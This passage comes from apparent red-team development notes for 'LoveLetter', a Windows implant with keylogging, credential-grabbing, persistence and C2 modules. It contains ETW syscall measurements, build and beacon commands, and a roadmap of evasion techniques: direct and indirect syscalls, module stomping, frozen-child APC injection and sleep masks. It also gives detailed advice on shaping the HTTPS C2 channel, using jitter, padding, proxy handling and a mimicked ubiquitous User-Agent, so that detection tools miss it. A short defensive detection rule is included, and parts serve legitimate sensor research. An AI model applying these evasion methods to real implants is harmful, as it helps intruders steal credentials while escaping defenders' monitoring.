pythonforwindows), and frames outside ntdll are classified against the live
module map instead of being left as raw addresses.

**Environment.** VM `<lab-vm-ip>`, Windows 10.0.26100.10251 x64, elevated,
Python 3.12.10 (embeddable) + pywintrace 0.3.0 + pefile 2024.8.26; payload
`loveletter-v0.6.1-v3chan` (601,088 B, sha256
`834dc29f434a3426bf62cca3ec067f5e3ea4397a2830a24cb6f4500103813dd5`).

```
C:\Py312\python.exe C:\lab\etw_syscall_capture.py ^
  --spawn "C:\lab\LoveLetter.exe --no --bypass=<mode> --skip=persist,keylog,creds,grab --quiet-payload --no-c2 --duration=8" ^
  --out C:\lab\sym_<mode>.jsonl --duration 14 --symbols C:\lab\symbols
C:\Py312\python.exe etw_syscall_report.py sym_none.jsonl sym_direct.jsonl sym_indirect.jsonl
```

**Measured (8 s runs, quiet payload, `--no-c2`).**

| mode | events | unbacked-leaf events | ntdll leaf + implant caller | what a stub syscall looks like |
|---|---:|---:|---:|---|
| `none` | 3,481 | 0 | 0 | `ntdll!NtWriteVirtualMemory+0x14` → `KERNELBASE.dll+0x8e2ae` → `LoveLetter.exe+0x7b4a` |
| `direct` | 3,529 | **6** | 0 | single-frame user stack, leaf `unbacked:0x7ffb7ac8000a` (stub pages 0x10000–0x50000 below ntdll's `0x7ffb7ac90000`) |
| `indirect` | 3,525 | 0 | **6** | `ntdll!NpClose+0x14` → `LoveLetter.exe+0x7b05` → `LoveLetter.exe+0x1767b` (no KERNELBASE frame) |

The six events are the same six syscalls in both bypass modes —
`NtAllocateVirtualMemory` ×2, `NtProtectVirtualMemory` ×2, `NtOpenProcess`,
`NtWriteVirtualMemory` — which is exactly the loader's own counter line
(`alloc=2 write=1 protect=2 openproc=1`). ETW loss was zero in all three runs
(`events_lost=0`, `real_time_buffers_lost=0`). Captures:
`sym_none.jsonl` `4d6e55d3…9311`, `sym_direct.jsonl` `d63e5525…5107`,
`sym_indirect.jsonl` `19e09b5e…3c27b`, calc-payload run
`ll_direct_calc.jsonl` `1620cb51…e3b2`.

Findings:

1. **Direct syscalls are visible to a kernel ETW witness.** The stub executes
   `syscall` from a private page allocated just below ntdll; the stack walk
   reports one unbacked frame and stops there (the stub carries no unwind
   data), so the event is a single-frame stack with an unbacked leaf. Nothing
   about the syscall is hidden — only the userland hook is bypassed.
2. **Indirect syscalls hide the leaf but not the shape.** The leaf is a real
   ntdll address (the gadget), so no unbacked frame appears — but the caller
   chain runs straight from that ntdll frame into the implant image with no
   KERNELBASE/KERNEL32 frame in between, and the leaf's public symbol
   (`ntdll!NpClose+0x14`) does not match the syscall the kernel reports. Both
   facts are visible in the same event.
3. **The baseline is clean.** `--bypass=none` produces neither signal in 3,481
   events.
4. **A payload thread is the loudest thing in the trace.** With the calc demo
   payload (`--bypass=direct`, no `--quiet-payload`), 231 of 3,858 events carry
   unbacked frames — 125 at `0x2c3a22700b7` and 100 at `0x2c3a22800b7`, the two
   injected copies — on top of the six stub events.
5. **One comparison is noise, not signal.** "`Nt*` leaf symbol ≠ kernel syscall"
   is 129 events in *all three* runs, the clean baseline included; it is an
   artifact of nearest-public-symbol lookup. The caller-shape rule in finding 2
   is the discriminator, not the symbol comparison.

**Defensive mirror.** A kernel-ETW detector needs no ntdll hooks at all: flag
any `SysCallEnter` whose stack walk either (a) ends in an unbacked frame, or
(b) puts the implant image directly above an ntdll frame with no API-layer
frame between them. Both rules are per-event, cheap, and independent of the
syscall number.

**Caveats.** 64-bit only; the stack walk is depth-limited and stub frames
terminate it early; symbol enrichment needs the build's PDBs (msdl, cached in
`C:\lab\symbols`); the session is system-wide — every process's syscalls are
consumed and filtered to the target PID at pair time. Status: `unverified`
(one engineer, one run per mode, one build).

## Build / run

```
MSYS_NO_PATHCONV=1 cmd /c build.bat     # vcvars64, /std:c++20 /MT
build\LoveLetter.exe --version          # prints loveletter-v0.6-v3chan
build\LoveLetter.exe --no --bypass=indirect --edr --duration=5
build\LoveLetter.exe --mft              # elevated token required
build\LoveLetter.exe --tensor           # tensor-decoded payload
```

v3 HTTPS listener + v3 client (loopback):

```
python tools\c2_server.py --port 4444 --https-port 8443 --events build\lab\events.jsonl
build\LoveLetter.exe --no --skip=persist,keylog,creds,grab,loader ^
  --c2=127.0.0.1:8443 --c2-proto=v3 --c2-interval=1 --duration=6
python tools\c2_measure.py build\lab\events.jsonl
```

Keygen UI only (no payload modules — safe on the host):

```
cmd /c build_uitest.bat                                  # UI-only build
python tools\shot.py build\keygen_ui_test.exe "loveletter v1.0" out.png
python tools\answer_test.py build\keygen_ui_test.exe     # clicks [Yes] / [No]
python tools\retro_bg.py                                 # re-bake res\girl.png
```

## Next moves

1. ~~Lift sideslip's primitives into the lab loader~~ — **done
   2026-12-12**, see "Stomp contrast" above: module stomping +
   ret-chain landed (`--stomp`), Peregrine-class flags 8 → 0 at equal
   noise floor; remaining tells measured and documented. Follow-ups
   opened by the measurement: module-context filter for the imgprivate
   detector, mapview stack-context rule, candidate-probing footprint.
5. **EdrSim v3** — DONE 2026-12-12 (see "EdrSim v3 contrast"): orphan-image
   cross-view sweep catches the stomp donor (0 vs 24 regions), imgprivate
   module-context filter isolates the real frames (0 vs 8), freeze tell
   armed. Negative results recorded: per-call mapview hook check is blind
   to direct-syscall mapping (keep the sweep as the sensor), stack-depth
   userctx does not discriminate loader noise.
   **Corrected 2026-12-13** (see "EdrSim v3.1 contrast"): the imgprivate
   axis of that result rested on a defective predicate, so "0 vs 8" was
   wrong — the corrected figure is 0 vs 6-7 frames, and the noise floor
   was the predicate, not relocation. The orphan-image sweep result
   (0 vs non-zero) is unaffected.
6. **Frozen-child execution rung** — Early Cryo Bird + stomp: spawn
   the frozen child (job list attribute), stomp the payload into its
   signed-DLL pages, queue the APC, thaw — payload executes before any
   usermode EDR instrumentation exists in that process. Measure against
   EdrSim v3's freeze tell: the ordering win costs a visible
   `JobObjectFreezeInformation` call; that trade is the next contrast.
7. **Sequence-rule exercise on the VM image** — write the Elastic/Defender
   rule that keys on the chain (HKCU Run write → cross-process
   write+protect within N seconds), prove it fires on the toy, then
   evolve the toy against it.
8. **Enterprise-authorized engagement test** — scoped C2, per-module
   skip flags for minimal footprint per engagement.
9. VM iteration notes: seed a sacrificial same-user process so
   remote-inject exercises a true cross-process target; confirm the
   Chrome harvest path on an image with Chrome installed (host and VM
   both read Edge only).
10. **C2 ramp — next rungs** (opened 2026-12-13, see
   `wiki/techniques/c2-evasion.md`): TLS transport with a chosen JA4;
   task-result length shaping; one long-lived connection instead of one
   per cycle; per-engagement key material instead of the static key in
   `src/Config.h`; run the same rig against the engagement product's own
   telemetry rather than against the modelled detectors.
11. **BCrypt GCM is unusable on this host** (negative result,
   2026-12-13): `BCryptEncrypt`/`BCryptDecrypt` with
   `BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO` return
   `STATUS_INVALID_PARAMETER` (0xC0000008) in every shape, including a
   decrypt of the published NIST vector with the correct key and a plain
   AES-CBC encrypt with an explicit IV. Probe: `tools/gcm_bcrypt_probe.cpp`.
   The implant therefore carries its own AES-256-GCM (`src/Gcm.cpp`),
   proven against SP 800-38D vectors and against the Python server side.
12. **Anti-detection architecture** — proposal (2026-12-14), see
   `wiki/techniques/loveletter-antidetection-architecture.md`: v3 channel
   (HTTPS over Schannel, per-engagement ECDH keys, padding, one wait per
   interval), data-arena sleep mask (never the image — protection-cycle tell),
   EdrSim v4–v6 sensor rungs, and `labs/*/archive/` versioned binaries with a
   MANIFEST so every sensor version is re-runnable. **Rungs 1–2 built
   2026-12-15** (see "Rung 2" above); rungs 3–5 still proposals.
13. **Rung 2 follow-ups:** VM pcap pass (Zeek/Suricata/JA4) — no sensor tools
   on this host; tune `c2_measure.py` on a longer exp-jitter capture.
   Rung 3 needs the sleep-mask source read (Zilean / Ekko / Foliage / Shelter
   into `<reference-library>`) before choosing the key construction; operator decision on
   whether memory-resident rungs 4–5 are in v0.6–v0.7 is still open.
14. **Rung 2 independent review** (2026-12-15, second pass on the same
   host, before any production version). Status of the worker's claims after
   re-running them with tools:

   | Claim | Result | Evidence |
   |---|---|---|
   | Archive layer (hashes, manifest, `--version`, tags) | **verified** | build == archive == manifest, 0 mismatches (`sha256sum`, `archive_build.py --list`) |
   | v3 crypto (ECDH, HKDF, ECDSA, GCM) | **verified** | `test_v3_crypto.py`, `test_luv_crypto.py`, `v3_cng_probe.exe` all PASS on re-run; pinned server key matches `Config.h` |
   | v3 HTTPS channel end-to-end | **verified (host loopback, harvest skipped)** | handshake → register ×1 → 6 polls → clean exit in 8 s |
   | Wire shape (frames 512..512, LUV1 miss, per-request connections) | **verified** | `c2_measure.py` on the re-run: 7 frames 512..512, 8 req / 8 conn |
   | Exp-jitter regularity 0.098 | **verified from archived log** (cv 0.902); not with the binary default — see finding 3 |
   | EdrSim v4 thread-state contrast | **unverified** — worker's number, not re-run; sweep `flagged=0` is the expected result for an image-backed EXE (no unbacked frames by construction), not evidence of evasion |
   | VM run, pcap / JA4, second engineer | **not done** |

   Findings, ordered by what burns a channel first:

   1. **UA lies about the TLS stack.** `src/Http.cpp` sends a Chrome 131
      User-Agent from a WinHTTP (Schannel) client. JA4↔UA consistency checks
      (Cloudflare, Akamai) flag exactly this mismatch, and it contradicts the
      architecture's own argument (the JA4 is the OS stack's). Fix: no custom
      UA (WinHTTP default) or one consistent with Schannel.
   2. **Handshake frames are not padded.** Measured on the wire: a fixed
      83-byte `POST /api/v1/handshake` request and a 163-byte response, once
      per session — a unique per-tool NIDS signature while every other frame
      is bucketed to 546 bytes. Fix: pad handshake frames into the same
      bucket scheme.
   3. **Default jitter is `old` → the default beacon scores *regular*.**
      Re-run with defaults: cv 0.047, regularity 0.953 (bench detector
      threshold 0.35). The archived contrast used `exp` (cv 0.90) but the
      binary ships `old`; an operator who forgets the flag ships a periodic
      beacon. Fix: default `exp`.
   4. **`WINHTTP_ACCESS_TYPE_NO_PROXY`** ignores the system proxy; on a
      proxied network the beacon cannot reach the server and a direct
      connection is itself an anomaly. Fix: default proxy.
   5. **Registration reports the wrong OS.** `GetVersionExW` (`C2.cpp`)
      without a manifest returns 6.2.9200 on Windows 10 — the server logged
      `os=6.2.9200` for a 19045 host. Fix: `RtlGetVersion`.
   6. **Measurement boundary: hook-time callstack validation is off during
      the beacon phase.** `Main.cpp` calls the EdrSim validation toggle before
      the C2 phase because the detour's stack walk deadlocks against WinSock
      holding the loader lock. That is a sensor bug (EdrSim v4.1: make the
      detour loader-lock-safe), not a payload property; the v4 thread sweep
      and wake histogram do not depend on the flag and stand. Every v4
      "beacon phase" number must be read with this boundary stated.
   7. Shaping options, not defects: session token in the query string
      (`?session=<hex>`) → header or cookie; a new TLS session per request
      → one per cycle; `application/octet-stream` → JSON envelope.
   8. `c2_measure.py` regularity is `1 − cv`; values below 0 (v2 TCP −0.224)
      mean cv > 1, not an error.
   9. **Host hygiene:** `HKCU\...\Run\LoveLetter` is still present on the dev
      host from an earlier persistence check, pointing at `build\LoveLetter.exe
      --silent` — which is now the v0.6 build. Left in place pending operator
      decision.

   Next: a v0.6.1 patch for findings 1–5 (host-testable with the same rig),
   then the VM pass on the malware VM (full chain with v3, Defender live,
   DFIR checklist, EdrSim v4, `pktmon` capture + JA4 in Python), then the
   rung 3 source read.
15. **v0.6.1 verification pass** (2026-12-15, tag `loveletter-v0.6-v3chan` →
   `loveletter-v0.6.1-v3chan`, `edrsim-v4.1-threadstate`; commits `219f2b9`,
   `0caf2c6`). Every item-14 finding re-checked with tools before the VM pass.

   | Fix | Result | Evidence |
   |---|---|---|
   | 1 UA | **verified** | server log UA `WindowsSync/1.0 (Windows NT 10.0; Win64; x64)`; no browser UA in source; the two `Chrome` strings left in the binary are the creds/grabber browser paths |
   | 2 handshake padding | **verified** | wire: req bytes `[0, 546]`, resp bytes `[0, 546]`; the 83/163 signature is gone (client `encodeFixedPadded(hello, kV3HandshakeWire)`, server `V3_HANDSHAKE_WIRE_LEN = 34 + 512`) |
   | 3 default jitter | **verified** | `C2.h` `Jitter::Exp` default; defaults-only 25 s run: cv 0.937, regularity 0.063 (v3); archived v2 log re-measured 0.123 |
   | 4 proxy | **verified in source only** | `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY` for non-loopback, `NO_PROXY` for loopback; not exercised — no proxy on the bench. Note: AutoProxy does WPAD/DHCP discovery on first use (extra `wpad.dat` traffic, slower first connect) |
   | 5 OS | **verified** | server log `os=10.0.19045`; `RtlGetVersion` via `GetProcAddress(ntdll)` with `GetVersionExW` fallback |
   | 6 boundary docs | **verified** | chain page (lines 35, 511–542, 678), architecture page (v4 row), `PROVENANCE.md` |
   | 7 Run key | **verified** | `reg query` returns "unable to find the specified registry key or value" |
   | Artifacts | **verified** | build == archive == manifest, 24 artifacts, 0 mismatches; `LoveLetter.exe` sha256 `8fc454b5…77ff85` (568,320 B), `EdrSim.dll` sha256 `d3bb68f9…82c914d` (178,688 B); `--version` → `loveletter-v0.6.1-v3chan` |
   | EdrSim v4.1 instrumented v3 | **verified (host)** | exit 0; `V4 SENSOR stop sweeps=188 flagged=0 unbacked=0 orphan=0 waits=242 hist=146,6,6,55,18,3,1` |
   | v0.5 poll-loop contrast on v4.1 | **reproduced** | `hist=57,1,75,30,0,0,0` — 75 of 165 waits in the 150–350 ms bucket vs 6 of 242 on v3: the cluster is a *proportion* (45% vs 3%), not a presence/absence |
   | VM, pcap / JA4, second engineer | **not done** | next pass |

   EdrSim v4.1 diff (`edrsim-v4-threadstate` → `edrsim-v4.1-threadstate`,
   +75/−19): `thread_local` removed from the `logf` recursion guard and the
   wait-tick slot — the wait hooks can fire during `LdrpInitializeThread
   before a new thread's TLS array exists (crash class, correctly fixed);
   per-thread wait ticks now live in a fixed TLS-free slot table.

   New findings from this pass:

   1. **Rig pitfall (cost one false "handshake 400" result):** the venv
      `python.exe` is a launcher; killing the pid bash returns kills the
      wrapper and the real interpreter keeps listening, and
      `HTTPServer.allow_reuse_address` lets a fresh server bind the same
      port *alongside* the stale one — the stale (v0.6, unpadded) server won
      the connection and answered 400 to the v0.6.1 padded hello. Rule:
      before any measurement, `netstat -ano | grep LISTEN` the port and
      confirm exactly one owner; shut down by that pid, never by `$!`.
   2. **EdrSim v4.1 orphan sweep has a stale-cache false positive
      (hypothesis).** One of two clean v3 instrumented runs reported
      `flagged=1 orphan=11`; the repeat was `orphan=0`. The sweep caches PEB
      module ranges for ~1 s (`modAge = 10` at 100 ms), so a thread whose
      stack passes through a DLL the loader mapped within the last second
      (WinHTTP's lazy dependencies on the first requests) classifies as
      orphan-image for one sweep. Experiment that settles it: log the orphan
      return address on a flagged sweep and check that it falls inside a DLL
      whose load event is < 1 s old. v4.2 fix: re-walk the PEB on a sweep
      that finds an orphan before counting it (or invalidate the cache from
      `LdrRegisterDllNotification`). A false positive on the stomping
      detector would make the rung-5 measurement lie.
   3. **Residual on the UA:** `WindowsSync/1.0` is consistent with Schannel
      but unique — one `http.user_agent contains "WindowsSync"` rule names
      the tool. For a production channel use the UA of a real, ubiquitous
      Schannel client (`Microsoft-CryptoAPI/10.0`, sent by every Windows
      host for CRL/OCSP fetches) or send none.

   Next: VM pass on the malware VM (full chain with v3, Defender live, DFIR
   checklist, EdrSim v4.1 with the boundary stated, `pktmon` capture + JA4
   in Python), then the rung 3 source read.
